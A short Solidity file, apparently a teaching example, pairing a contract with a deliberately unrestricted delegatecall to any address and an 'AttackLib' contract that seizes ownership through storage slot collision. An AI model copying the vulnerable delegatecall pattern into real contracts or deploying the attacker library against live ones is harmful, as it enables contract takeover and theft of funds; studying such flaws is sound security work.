// SPDX-License-Identifier: MIT
pragma solidity ^0.6.0;

contract DelegatecallVuln {
    address public owner;
    uint256 public num;

    constructor() public {
        owner = msg.sender;
    }

    // Delegates to arbitrary address - storage collision risk
    function setNum(address _lib, uint256 _num) public {
        (bool success, ) = _lib.delegatecall(
            abi.encodeWithSignature("setNum(uint256)", _num)
        );
        require(success, "Delegatecall failed");
    }
}

// Attacker library can overwrite owner via storage slot collision
contract AttackLib {
    address public owner; // slot 0 - same as DelegatecallVuln.owner
    uint256 public num;

    function setNum(uint256 _num) public {
        owner = msg.sender; // Overwrites slot 0 of calling contract
    }
}
